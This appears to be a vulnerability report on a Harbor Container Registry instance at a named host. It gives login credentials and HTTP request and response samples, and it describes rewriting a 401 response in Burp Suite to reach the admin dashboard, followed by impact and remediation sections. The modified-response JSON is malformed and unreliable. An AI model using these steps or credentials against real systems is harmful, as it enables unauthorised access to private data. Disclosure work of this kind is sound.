## Authentication bypass leads to Information Disclosure

## Description
**Affected URL:** https://airforce.pwnedbox.site/

The Harbor Container Registry application exposes an administrative dashboard containing project, repository, storage, and user information. During testing, the `/api/v2.0/users/current` endpoint initially returned an HTTP 401 Unauthorized response. After manipulating the intercepted response in Burp Suite, the application displayed the Harbor dashboard under the `admin` account.

## Steps to Reproduce
1. Navigate to https://airforce.pwnedbox.site/.
2. Enter the following credentials:
   - **Username:** `Admin123`
   - **Password:** `Admin`
3. Intercept the application's requests using Burp Suite.
4. Locate the request to `/api/v2.0/users/current`.
5. Observe the original server response returning HTTP 401 Unauthorized.
6. Modify the intercepted response as demonstrated during testing and forward it to the browser.
7. Observe the resulting HTTP 200 response.
8. Verify that the Harbor dashboard is displayed under the `admin` account.

## POC (Proof of Concept)

**Affected URL:** https://airforce.pwnedbox.site/

**HTTP Method:** GET

**Affected Endpoint:** `/api/v2.0/users/current`

**Credentials:**
```text
Username: Admin123
Password: Admin
```

**HTTP Request:**
```http
GET /api/v2.0/users/current HTTP/2
Host: airforce.pwnedbox.site
```

**Original Server Response:**
```http
HTTP/2 401 Unauthorized
Content-Type: application/json; charset=utf-8
```

```json
{
  "errors": [
    {
      "code": "UNAUTHORIZED",
      "message": "UnAuthorize"
    }
  ]
}
```

**Modified Response:**
```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
```

```json
{"errors":[{,"message":"Authorize"}]}
```

**Observed Result:**
- The original server response returned HTTP `401 Unauthorized`.
- The response contained an `UNAUTHORIZED` error.
- After modifying the intercepted response, HTTP `200 OK` was observed.
- The application displayed the Harbor dashboard under the `admin` account.
- The dashboard exposed the following information:
  - **Projects:** 6 (2 public and 4 private)
  - **Repositories:** 148
  - **Storage Used:** 812 GB of 2 TB
  - **Users:** 5 (2 admins)
  - Project names, access levels, repository counts, pull counts, and creation dates.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/da078c2f-5a49-4cd0-94b4-b4d26311cc42" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/9061a3d1-ec4e-4a5c-8dcb-7334aa1c3e79" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/dcf8222b-ac07-490a-9473-6539262c4617" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/7c7c5d05-e5f0-419d-981f-bb3606f89d38" />

## Impact
- Unauthorized visibility of administrative dashboard information.
- Exposure of private project names and repository metadata.
- Disclosure of registry storage usage and user statistics.
- Potential exposure of sensitive organizational information.
- If backend APIs do not independently enforce authorization, unauthorized access may extend to protected resources and operations.

## Remediation
1. Enforce authentication and authorization on the server for every protected endpoint.
2. Never rely on client-side response values to establish an authenticated session.
3. Validate the user's session and permissions before returning registry or project information.
4. Ensure private project and repository data is accessible only to authorized users.
5. Return appropriate `401 Unauthorized` or `403 Forbidden` responses when authentication or authorization fails.
6. Monitor and log suspicious authentication and access attempts.
